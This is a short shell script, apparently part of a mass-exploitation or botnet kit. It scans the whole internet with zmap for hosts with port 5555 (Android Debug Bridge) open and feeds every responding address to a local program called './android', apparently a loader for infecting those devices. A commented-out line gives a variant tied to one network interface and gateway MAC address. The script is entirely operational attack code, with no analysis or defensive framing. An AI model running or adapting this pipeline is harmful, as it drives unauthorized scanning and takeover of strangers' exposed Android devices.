ulimit -n 999999;
zmap -p 5555 -o- -q -v0 -T3 | awk {'print $1":5555"'} | ./android
#sudo zmap -p 5555 -i wlp0s20f3 --gateway-mac=7c:7b:68:12:86:4c -o- | awk '{print $1":5555"}' | ./android